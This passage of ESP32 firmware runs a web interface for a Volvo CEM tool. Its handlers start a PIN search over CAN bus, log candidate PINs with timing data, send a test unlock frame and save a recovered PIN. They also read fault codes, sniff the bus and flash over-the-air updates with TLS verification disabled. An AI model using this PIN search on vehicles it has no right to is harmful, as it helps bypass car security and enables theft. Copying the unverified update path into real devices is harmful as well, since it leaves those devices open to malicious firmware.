    wifiConfigured = false;
  }
  prefs.end();

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(SETUP_SSID, SETUP_PASS);
  WiFi.disconnect(false);
  WiFi.begin(homeSSID.c_str(), homePASS.c_str());
  uint8_t t = 0;
  while (WiFi.status() != WL_CONNECTED && t < 24) {
    delay(250);
    t++;
  }
  String page = "<body style='margin:0;background:#070d18;color:#d7e6f7;font-family:system-ui,sans-serif;padding:28px'>";
  if (WiFi.status() == WL_CONNECTED) {
    page += "<h2 style='color:#3dd68c'>Connected</h2><p>Home IP " + WiFi.localIP().toString() + "</p>";
    page += "<p>This device AP is still " + WiFi.softAPIP().toString() + "</p>";
  } else {
    page += "<h2 style='color:#ff6b7a'>Home network failed</h2><p>Interface stays on the setup AP at " + WiFi.softAPIP().toString() + "</p>";
  }
  if (!remember) page += "<p>Network was not saved.</p>";
  page += "<p><a style='color:#8ebfff' href='/?main=1'>Open interface</a></p></body>";
  server.send(200, "text/html", page);
}

static void handleStatus() {
  char st[96];
  copyStatus(st, sizeof(st));
  if (searching && startTime) frozenSec = (millis() - startTime) / 1000;
  uint32_t sec = frozenSec;
  String net = "AP " + WiFi.softAPIP().toString();
  if (WiFi.status() == WL_CONNECTED) net += "  STA " + WiFi.localIP().toString();

  char detail[80];
  int stage;
  int pct;
  uint32_t usec;
  portENTER_CRITICAL(&statusMux);
  stage = updStage;
  pct = updPct;
  strncpy(detail, updDetail, sizeof(detail) - 1);
  detail[sizeof(detail) - 1] = 0;
  if (updStartMs && stage >= 1 && stage <= 3) usec = (millis() - updStartMs) / 1000;
  else usec = updFrozenSec;
  portEXIT_CRITICAL(&statusMux);

  String s = "{";
  s += "\"status\":\"" + jsonEscape(String(st)) + "\",";
  s += "\"pin\":\"" + pinText() + "\",";
  s += "\"attempts\":" + String(attempts) + ",";
  s += "\"time\":" + String(sec) + ",";
  s += "\"gap\":" + String(lastGap) + ",";
  s += "\"rtt\":" + String(lastRtt) + ",";
  s += "\"tx\":" + String(txCount) + ",";
  s += "\"rx\":" + String(rxCount) + ",";
  s += "\"ovf\":" + String(canOverrun) + ",";
  s += "\"avg\":" + String(replyAvg) + ",";
  s += "\"algo\":" + String(algoMode) + ",";
  s += "\"bytes\":" + String(calcBytes) + ",";
  s += "\"samples\":" + String(simpleSamples) + ",";
  s += "\"scale\":" + String(sampleScale) + ",";
  s += "\"shuffle\":" + String(shuffleIdx) + ",";
  s += "\"logSize\":" + String(logSize) + ",";
  s += "\"saved\":\"" + jsonEscape(savedPin) + "\",";
  s += "\"updStage\":" + String(stage) + ",";
  s += "\"updPct\":" + String(pct) + ",";
  s += "\"updSec\":" + String(usec) + ",";
  s += "\"updText\":\"" + jsonEscape(String(detail)) + "\",";
  s += "\"net\":\"" + jsonEscape(net) + "\"";
  s += "}";
  server.send(200, "application/json", s);
}

static void handleSetAlgo() {
  if (server.hasArg("mode")) {
    algoMode = server.arg("mode").toInt() ? 1 : 0;
    prefs.begin("cfg", false);
    prefs.putInt("alg2", algoMode);
    prefs.end();
  }
  server.send(200, "text/plain", "OK");
}

static void handleStart() {
  if (!searching) {
    searching = true;
    found = false;
    attempts = 0;
    knownBytes = 0;
    revealAll = false;
    startTime = millis();
    frozenSec = 0;
    logIdx = 0;
    logCount = 0;
    memset(pin, 0, sizeof(pin));
    memset(wirePin, 0, sizeof(wirePin));
    setStatus("Searching");
  }
  server.send(200, "text/plain", "OK");
}

static void handleStop() {
  searching = false;
  setStatus("Stopped");
  server.send(200, "text/plain", "OK");
}

static void handleExport() {
  if (!logBuf || logCount == 0) {
    server.send(200, "text/plain", "No log data");
    return;
  }
  bool was = pauseSearch;
  pauseSearch = true;
  delay(30);
  server.sendHeader("Content-Disposition", "attachment; filename=volvo_search.csv");
  server.setContentLength(CONTENT_LENGTH_UNKNOWN);
  server.send(200, "text/csv", "");
  server.sendContent("pin,gap_us,rtt_us,verified\n");
  int start = (logCount < logSize) ? 0 : logIdx;
  int count = logCount;
  char line[64];
  for (int i = 0; i < count; i++) {
    LogEntry& e = logBuf[(start + i) % logSize];
    snprintf(line, sizeof(line), "%02X%02X%02X%02X%02X%02X,%u,%u,%u\n",
             e.pin[0], e.pin[1], e.pin[2], e.pin[3], e.pin[4], e.pin[5],
             e.gap_us, e.rtt_us, e.ok);
    server.sendContent(line);
  }
  server.sendContent("");
  pauseSearch = was;
}

static void holdBus() {
  pauseSearch = true;
  delay(20);
}

static void releaseBus() { pauseSearch = false; }

static String hexFrame(const twai_message_t& r) {
  String s = String(r.identifier, HEX);
  s += r.extd ? " X " : " S ";
  for (int i = 0; i < r.data_length_code; i++) {
    if (r.data[i] < 16) s += "0";
    s += String(r.data[i], HEX);
  }
  return s;
}

static void handleInfo() {
  holdBus();
  String result = "CEM info\n";
  uint8_t req[8] = {0xCB, CEM_HS_ID, 0xB9, 0xF0, 0, 0, 0, 0};
  Attempt a;
  if (!sendRaw(req, &a, true)) {
    result += "TX failed\n";
    releaseBus();
    server.send(200, "text/plain", result);
    return;
  }
  uint32_t pn = 0;
  int frame = 0;
  uint32_t until = millis() + 400;
  int seen = 0;
  if (a.got) {
    result += "first: " + String(a.id, HEX) + " ";
    for (int i = 0; i < 8; i++) {
      if (a.reply[i] < 16) result += "0";
      result += String(a.reply[i], HEX);
    }
    result += "\n";
    if (a.reply[0] & 0x80) {
      pn = bcdToBin(a.reply[5]);
      pn = pn * 100 + bcdToBin(a.reply[6]);
      pn = pn * 100 + bcdToBin(a.reply[7]);
      frame = 1;
    }
  }
  while ((int32_t)(until - millis()) > 0 && seen < 8) {
    twai_message_t r;
    if (twai_receive(&r, pdMS_TO_TICKS(40)) != ESP_OK) continue;
    if ((r.identifier & 0xFFFF) != 3 && (r.identifier & 0xFFFF) != 5) continue;
    seen++;
    result += hexFrame(r) + "\n";
    if (frame == 0 && (r.data[0] & 0x80)) {
      pn = bcdToBin(r.data[5]);
      pn = pn * 100 + bcdToBin(r.data[6]);
      pn = pn * 100 + bcdToBin(r.data[7]);
      frame = 1;
    } else if (frame == 1 && !(r.data[0] & 0x40)) {
      pn = pn * 100 + bcdToBin(r.data[1]);
      frame = 2;
    }
  }
  if (frame == 2) result += "Part: " + String(pn) + "\n";
  else result += "Part not decoded. Frames above are raw.\n";
  result += "TX " + String(txCount) + " RX " + String(rxCount) + "\n";
  releaseBus();
  server.send(200, "text/plain", result);
}

static void feedD2(D2Acc& a, const uint8_t* d) {
  uint8_t kind = d[0] & 0xC0;
  if (kind == 0xC0) {
    int n = d[0] & 7;
    if (n < 2 || d[1] != CEM_HS_ID) return;
    int pay = n - 1;
    if (pay > 6) pay = 6;
    memcpy(a.buf, d + 2, pay);
    a.len = pay;
    a.done = true;
    a.on = false;
    return;
  }
  if (kind == 0x80) {
    if (d[1] != CEM_HS_ID) return;
    memcpy(a.buf, d + 2, 6);
    a.len = 6;
    a.seq = 1;
    a.on = true;
    a.done = false;
    return;
  }
  if (!a.on || a.len > 70) return;
  if (kind == 0x00) {
    if ((d[0] & 7) != a.seq) { a.on = false; return; }
    a.seq = (a.seq + 1) & 7;
    memcpy(a.buf + a.len, d + 1, 7);
    a.len += 7;
    return;
  }
  if (kind == 0x40) {
    int n = d[0] & 7;
    if (n > 7) n = 7;
    memcpy(a.buf + a.len, d + 1, n);
    a.len += n;
    a.done = true;
    a.on = false;
  }
}

static const char* cemText(uint16_t code) {
  switch (code) {
    case 0x1A06: case 0x1A07: return "питание 15";
    case 0x1A08: case 0x1A09: case 0x1A40: return "питание 50";
    case 0x1A51: return "нет связи SRS";
    case 0x1A52: return "нет связи с дверью водителя";
    case 0x1A53: return "нет связи с дверью пассажира";
    case 0x1A54: return "нет связи с сиденьем";
    case 0x1A55: return "нет связи с климатом";
    case 0x1A56: return "нет связи с панелью";
    case 0x1A57: return "нет связи с RTI";
    case 0x1A58: return "нет связи с телефоном";
    case 0x1A59: return "нет связи с аудио";
    case 0x1A5A: return "нет связи с REM";
    case 0x1A5B: return "нет связи с кнопками руля";
    case 0x1A5C: return "нет связи с UEM";
    case 0x1A5D: return "нет связи с дросселем";
    case 0x1A5E: return "нет связи с датчиком угла руля";
    case 0x1A5F: return "нет связи с ABS";
    case 0x1A61: return "нет связи с коробкой";
    case 0x1A62: return "нет связи с двигателем";
    case 0x1A63: return "нет связи с AEM";
    case 0x1A64: return "нет связи с Haldex";
    case 0x1A65: return "нет связи с SUM";
    case 0x1A66: return "нет связи с ICM";
    case 0xDF03: case 0xDF06: return "низкая шина на плюс";
    case 0xDF04: return "низкая CAN-L на массу";
    case 0xDF05: return "низкая CAN-H на массу";
    case 0xDF13: case 0xDF16: return "высокая шина на плюс";
    case 0xDF14: return "высокая CAN-L на массу";
    case 0xDF15: return "высокая CAN-H на массу";
    default:
      if ((code >> 8) == 0x1D) return "внутренняя ошибка CEM";
      if ((code >> 8) == 0x1A && (code & 0xFF) >= 0x51) return "нет связи с блоком";
      return "нет текста в списке";
  }
}

static bool askCem(const uint8_t req[8], D2Acc& acc, String& raw, int waitMs) {
  drainRx();
  twai_message_t m = {};
  m.identifier = CAN_CMD_ID;
  m.extd = 1;
  m.data_length_code = 8;
  memcpy(m.data, req, 8);
  if (twai_transmit(&m, pdMS_TO_TICKS(20)) != ESP_OK) return false;
  txCount++;
  uint32_t until = millis() + waitMs;
  int seen = 0;
  while ((int32_t)(until - millis()) > 0 && !acc.done && seen < 20) {
    twai_message_t r;
    if (twai_receive(&r, pdMS_TO_TICKS(40)) != ESP_OK) continue;
    rxCount++;
    if (!r.extd) continue;
    seen++;
    raw += hexFrame(r) + "\n";
    feedD2(acc, r.data);
  }
  return acc.len > 0;
}

static void appendCodes(const D2Acc& acc, String& result) {
  if (acc.len == 0) {
    result += "Ошибки: CEM молчит\n";
    return;
  }
  if (acc.len >= 3 && acc.buf[0] == 0x7F) {
    result += "Ошибки: отказ 7F\n";
    return;
  }
  if (acc.len < 2 || acc.buf[0] != 0xEE) {
    result += "Ошибки: ответ не список\n";
    return;
  }
  int i = (acc.buf[1] == 0x11) ? 2 : 1;
  int n = 0;
  while (i + 1 < acc.len) {
    uint16_t code = ((uint16_t)acc.buf[i] << 8) | acc.buf[i + 1];
    if (code == 0) break;
    char num[8];
    snprintf(num, sizeof(num), "%04X", code);
    result += "CEM-";
    result += num;
    result += " ";
    result += cemText(code);
    result += "\n";
    n++;
    i += 2;
  }
  if (n == 0) result += "Сохранённых ошибок нет\n";
  else if (n >= 10) result += "Список полный, старые могли вытесниться\n";
}

static void handleCodes() {
  holdBus();
  String result = "Ошибки CEM\n";
  uint8_t req[8] = {0xCB, CEM_HS_ID, 0xAE, 0x11, 0, 0, 0, 0};
  D2Acc acc = {};
  String raw;
  if (!askCem(req, acc, raw, 600) && raw.length() == 0) result += "Передача не прошла или CEM молчит\n";
  else appendCodes(acc, result);
  if (raw.length()) result += raw;
  releaseBus();
  server.send(200, "text/plain", result);
}

static void handleCheck() {
  holdBus();
  String result = "Проверка CEM\n";
  uint8_t idreq[8] = {0xCB, CEM_HS_ID, 0xB9, 0xF0, 0, 0, 0, 0};
  D2Acc idn = {};
  String raw;
  bool idOk = askCem(idreq, idn, raw, 450);
  result += idOk ? "Номер детали: CEM ответил\n" : "Номер детали: нет ответа\n";
  if (raw.length()) result += raw;
  uint8_t dtc[8] = {0xCB, CEM_HS_ID, 0xAE, 0x11, 0, 0, 0, 0};
  D2Acc acc = {};
  raw = "";
  askCem(dtc, acc, raw, 600);
  appendCodes(acc, result);
  if (!idOk && acc.len == 0) {
    result += "CEM не отвечает. Проверь зажигание и 60 Ом между контактами 6 и 14.\n";
  }
  result += "TX " + String(txCount) + " RX " + String(rxCount) + "\n";
  releaseBus();
  server.send(200, "text/plain", result);
}

static void handleListen() {
  holdBus();
  String result = "Шина 3 с\n";
  struct Hit { uint32_t id; uint16_t n; bool ext; };
  Hit hits[12] = {};
  int nh = 0;
  uint32_t t0 = millis();
  int count = 0;
  while (millis() - t0 < 3000) {
    twai_message_t r;
    if (twai_receive(&r, pdMS_TO_TICKS(40)) != ESP_OK) continue;
    count++;
    rxCount++;
    int slot = -1;
    for (int i = 0; i < nh; i++) {
      if (hits[i].id == r.identifier && hits[i].ext == r.extd) { slot = i; break; }
    }
    if (slot < 0 && nh < 12) {
      hits[nh].id = r.identifier;
      hits[nh].ext = r.extd;
      hits[nh].n = 0;
      slot = nh++;
    }
    if (slot >= 0 && hits[slot].n < 65535) hits[slot].n++;
  }
  if (count == 0) result += "Тишина. Зажигание во втором положении, контакты 6 и 14.\n";
  else {
    result += "Кадров: " + String(count) + "\n";
    for (int i = 0; i < nh; i++) {
      char line[32];
      snprintf(line, sizeof(line), "%s %lX  x%u\n", hits[i].ext ? "X" : "S",
               (unsigned long)hits[i].id, hits[i].n);
      result += line;
    }
    if (count > nh) result += "Показаны первые разные номера.\n";
  }
  releaseBus();
  server.send(200, "text/plain", result);
}

static void handleSpeedScan() {
  holdBus();
  canPauseGuard = true;
  delay(60);
  String result = "Speed scan\n";
  const uint32_t speeds[] = {125000, 250000, 500000, 1000000};
  const char* names[] = {"125k", "250k", "500k", "1M"};
  for (int i = 0; i < 4; i++) {
    twai_stop();
    twai_driver_uninstall();
    delay(30);
    twai_general_config_t g = TWAI_GENERAL_CONFIG_DEFAULT(CAN_TX_PIN, CAN_RX_PIN, TWAI_MODE_NORMAL);
    twai_timing_config_t t = TWAI_TIMING_CONFIG_500KBITS();
    if (speeds[i] == 125000) t = TWAI_TIMING_CONFIG_125KBITS();
    else if (speeds[i] == 250000) t = TWAI_TIMING_CONFIG_250KBITS();
    else if (speeds[i] == 1000000) t = TWAI_TIMING_CONFIG_1MBITS();
    twai_filter_config_t f = TWAI_FILTER_CONFIG_ACCEPT_ALL();
    int rx = 0;
    if (twai_driver_install(&g, &t, &f) == ESP_OK && twai_start() == ESP_OK) {
      uint32_t t0 = millis();
      while (millis() - t0 < 700) {
        twai_message_t r;
        if (twai_receive(&r, pdMS_TO_TICKS(40)) == ESP_OK) rx++;
      }
      result += String(names[i]) + ": " + String(rx) + "\n";
    } else {
      result += String(names[i]) + ": init failed\n";
    }
  }
  twai_stop();
  twai_driver_uninstall();
  canReady = false;
  canNeedInstall = true;
  canPauseGuard = false;
  uint32_t wait = millis();
  while (!canReady && millis() - wait < 1000) delay(10);
  result += canReady ? "Restored 500k\n" : "500k restore failed\n";
  releaseBus();
  server.send(200, "text/plain", result);
}

static void setUpdate(int stage, int pct, const char* detail) {
  portENTER_CRITICAL(&statusMux);
  updStage = stage;
  updPct = pct;
  if (detail) {
    strncpy(updDetail, detail, sizeof(updDetail) - 1);
    updDetail[sizeof(updDetail) - 1] = 0;
  }
  if (stage >= 4) updFrozenSec = updStartMs ? (millis() - updStartMs) / 1000 : 0;
  char line[96];
  snprintf(line, sizeof(line), "%s %d%%", updDetail, pct);
  strncpy(statusBuf, line, sizeof(statusBuf) - 1);
  statusBuf[sizeof(statusBuf) - 1] = 0;
  portEXIT_CRITICAL(&statusMux);
}

static bool sameUpdate(uint32_t gen) { return gen == updGen; }

static int probeFirmware() {
  WiFiClientSecure c;
  c.setInsecure();
  c.setTimeout(12);
  if (!c.connect("raw.githubusercontent.com", 443, 12000)) return -1;
  c.print("GET /ic26avo-source/volvo-ultimate/main/firmware.bin HTTP/1.0\r\n"
          "Host: raw.githubusercontent.com\r\nConnection: close\r\n\r\n");
  uint32_t t0 = millis();
  while (!c.available() && (int32_t)(12000 - (millis() - t0)) > 0) delay(25);
  if (!c.available()) {
    c.stop();
    return -2;
  }
  String line = c.readStringUntil('\n');
  c.stop();
  int sp = line.indexOf(' ');
  return sp >= 0 ? line.substring(sp + 1).toInt() : -3;
}

static void updateTask(void* arg) {
  uint32_t gen = (uint32_t)(uintptr_t)arg;
  vTaskDelay(pdMS_TO_TICKS(300));
  if (!sameUpdate(gen)) vTaskDelete(NULL);
  canPauseGuard = true;
  setUpdate(2, 0, "Проверка файла");
  int code = probeFirmware();
  if (!sameUpdate(gen)) {
    canPauseGuard = false;
    vTaskDelete(NULL);
  }
  if (code != 200) {
    setUpdate(5, 0, (code == -1 || code == -2) ? "Сервер не ответил" : "Файл на сервере не найден");
    canPauseGuard = false;
    if (sameUpdate(gen)) updating = false;
    vTaskDelete(NULL);
  }
  setUpdate(2, 0, "Подключение");
  WiFiClientSecure client;
  client.setInsecure();
  client.setTimeout(20);
  httpUpdate.setFollowRedirects(HTTPC_STRICT_FOLLOW_REDIRECTS);
  httpUpdate.rebootOnUpdate(true);
  httpUpdate.onStart([]() { setUpdate(2, 0, "Загрузка"); });
  httpUpdate.onProgress([](int cur, int total) {
    int pct = total > 0 ? (int)((cur * 100L) / total) : 0;
    static int last = -1;
    if (pct == last) return;
    last = pct;
    if (pct >= 100) setUpdate(3, 100, "Запись");
    else setUpdate(2, pct, "Загрузка");
  });
  httpUpdate.onEnd([]() { setUpdate(4, 100, "Готово, перезагрузка"); });
  t_httpUpdate_return ret = httpUpdate.update(client, FW_URL);
  if (!sameUpdate(gen)) {
    canPauseGuard = false;
    vTaskDelete(NULL);
  }
  if (ret != HTTP_UPDATE_OK) {
    const char* why = "Ошибка загрузки";
    int err = httpUpdate.getLastError();
    if (ret == HTTP_UPDATE_NO_UPDATES) why = "Новой прошивки нет";
    else if (err == HTTP_UE_SERVER_FILE_NOT_FOUND || code == 404) why = "Файл на сервере не найден";
    else if (err == HTTP_UE_BIN_VERIFY_HEADER_FAILED) why = "Файл не является прошивкой";
    else if (err == HTTP_UE_TOO_LESS_SPACE) why = "Не хватает места";
    else if (err == HTTP_UE_SERVER_NOT_REPORT_SIZE) why = "Сервер не сообщил размер";
    char buf[80];
    snprintf(buf, sizeof(buf), "%s (%d)", why, err);
    setUpdate(5, updPct, buf);
  }
  canPauseGuard = false;
  if (sameUpdate(gen)) updating = false;
  vTaskDelete(NULL);
}

static void handleUpdateFw() {
  if (WiFi.status() != WL_CONNECTED) {
    setUpdate(5, 0, "Нет домашней сети");
    server.send(200, "text/plain", "Нет домашней сети");
    return;
  }
  uint32_t sec = updStartMs ? (millis() - updStartMs) / 1000 : 0;
  if (updating) {
    if (sec >= 50 && updPct == 0) {
      updGen++;
      updating = false;
      canPauseGuard = false;
      setUpdate(5, 0, "Прервано, можно повторить");
      server.send(200, "text/plain", "Прервано, можно повторить");
      return;
    }
    char msg[120];
    snprintf(msg, sizeof(msg), "%s, %d%%, %lu с", updDetail, updPct, (unsigned long)sec);
    server.send(200, "text/plain", msg);
    return;
  }
  searching = false;
  pauseSearch = true;
  updating = true;
  updStartMs = millis();
  updFrozenSec = 0;
  uint32_t gen = ++updGen;
  setUpdate(1, 0, "Подготовка");
  xTaskCreatePinnedToCore(updateTask, "update", 49152, (void*)(uintptr_t)gen, 2, NULL, 0);
  server.send(200, "text/plain", "Старт. Этап, проценты и время выше.");
}

static void handleTestFrame() {
  holdBus();
  uint8_t logical[6] = {0, 0, 0, 0, 0, 0};
  Attempt a;
  String result = "Test request 50 BE + 00 00 00 00 00 00\n";
  if (!sendUnlock(logical, &a, true, true)) result += "TX failed\n";
  else {
    result += "Gap " + String(a.gap) + " us\n";
    if (a.got) {
      result += "Reply id " + String(a.id, HEX) + " ";
      for (int i = 0; i < 8; i++) {
        if (a.reply[i] < 16) result += "0";
        result += String(a.reply[i], HEX);
      }
      result += a.unlocked ? "\nVerified\n" : "\nNot the PIN\n";
    } else {
      result += "No id 0x3 reply\n";
    }
  }
  releaseBus();
  server.send(200, "text/plain", result);
}

static void loadCfg() {
  prefs.begin("cfg", true);
  algoMode = prefs.getInt("alg2", 1);
  shuffleIdx = prefs.getInt("shuffle", 1);
  calcBytes = prefs.getInt("nbyte", 3);
  simpleSamples = prefs.getInt("samples", 8);
  sampleScale = prefs.getInt("scale", 20);
  logSize = prefs.getInt("logsize", 10000);
  savedPin = prefs.getString("pin", "");
  prefs.end();
  if (shuffleIdx < 0 || shuffleIdx > 3) shuffleIdx = 1;
  if (calcBytes < 2 || calcBytes > 4) calcBytes = 3;
  if (simpleSamples < 1 || simpleSamples > 50) simpleSamples = 8;
  if (sampleScale < 1 || sampleScale > 100) sampleScale = 20;
}

static void saveCfg() {
  prefs.begin("cfg", false);
  prefs.putInt("alg2", algoMode);
  prefs.putInt("shuffle", shuffleIdx);
  prefs.putInt("nbyte", calcBytes);
  prefs.putInt("samples", simpleSamples);
  prefs.putInt("scale", sampleScale);
  prefs.putInt("logsize", logSize);
  prefs.end();
}

static void handleSaveSettings() {
  searching = false;
  if (server.hasArg("algo")) algoMode = server.arg("algo").toInt() ? 1 : 0;
  if (server.hasArg("bytes")) calcBytes = constrain(server.arg("bytes").toInt(), 2, 4);
  if (server.hasArg("samples")) simpleSamples = constrain(server.arg("samples").toInt(), 1, 50);
  if (server.hasArg("scale")) sampleScale = constrain(server.arg("scale").toInt(), 1, 100);
  if (server.hasArg("shuffle")) shuffleIdx = constrain(server.arg("shuffle").toInt(), 0, 3);
  int newLog = logSize;
  if (server.hasArg("logsize")) newLog = constrain(server.arg("logsize").toInt(), 100, 10000);
  bool ok = true;
  if (newLog != logSize) ok = allocLog(newLog);
  saveCfg();
  server.send(200, "text/plain", ok ? "Settings saved" : "Settings saved, log size unchanged");
}

static void handleResetWiFi() {
  prefs.begin("wifi", false);
  prefs.clear();
  prefs.end();
  wifiConfigured = false;
  server.send(200, "text/plain", "WiFi cleared, rebooting");
  delay(400);
  ESP.restart();
}

static void startRadio(bool canOk) {
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(SETUP_SSID, SETUP_PASS);
  if (wifiConfigured && homeSSID.length()) {
    WiFi.begin(homeSSID.c_str(), homePASS.c_str());
    uint8_t t = 0;
    while (WiFi.status() != WL_CONNECTED && t < 16) {
      delay(250);
      t++;
    }
  }
  if (!canOk) setStatus("CAN error");
  else if (WiFi.status() == WL_CONNECTED) setStatus("Ready");
  else setStatus("AP ready");
}

void setup() {
  Serial.begin(115200);
  delay(200);

  prefs.begin("wifi", true);
  wifiConfigured = prefs.getBool("ok", false);
  if (wifiConfigured) {
    homeSSID = prefs.getString("ssid", "");
    homePASS = prefs.getString("pass", "");
  }
  prefs.end();

  loadCfg();
  bool canOk = false;
  if (!allocLog(logSize)) setStatus("Log alloc failed");

  xTaskCreatePinnedToCore(canGuardTask, "canguard", 4096, NULL, 5, NULL, 0);
  uint32_t canWait = millis();
  while (!canReady && millis() - canWait < 2000) delay(10);
  canOk = canReady;
  if (!canOk) setStatus("CAN error");

  startRadio(canOk);

  server.on("/", handleRoot);
  server.on("/scan", handleScan);
  server.on("/savewifi", HTTP_POST, handleSaveWiFi);
  server.on("/status", handleStatus);
  server.on("/start", handleStart);
  server.on("/stop", handleStop);
  server.on("/export", handleExport);
  server.on("/info", handleInfo);
  server.on("/codes", handleCodes);
  server.on("/check", handleCheck);
  server.on("/listen", handleListen);
  server.on("/speedscan", handleSpeedScan);
  server.on("/testframe", handleTestFrame);
  server.on("/updatefw", handleUpdateFw);
  server.on("/setalgo", handleSetAlgo);
  server.on("/savesettings", handleSaveSettings);
  server.on("/resetwifi", handleResetWiFi);
  server.begin();

  xTaskCreatePinnedToCore(searchTask, "search", 16384, NULL, 1, NULL, 1);
}

void loop() {
  server.handleClient();
  if (updating && updStartMs && updPct == 0 && updStage < 4) {
    if ((millis() - updStartMs) / 1000 >= 50) {
      updGen++;
      updating = false;
      canPauseGuard = false;
      setUpdate(5, 0, "Сервер не ответил");
    }
  }
  if (pinSavePending) {
    pinSavePending = false;
    char txt[20];
    snprintf(txt, sizeof(txt), "%02X %02X %02X %02X %02X %02X",
             wirePin[0], wirePin[1], wirePin[2], wirePin[3], wirePin[4], wirePin[5]);
    savedPin = txt;
    prefs.begin("cfg", false);
    prefs.putString("pin", savedPin);
    prefs.end();
  }
  delay(2);
}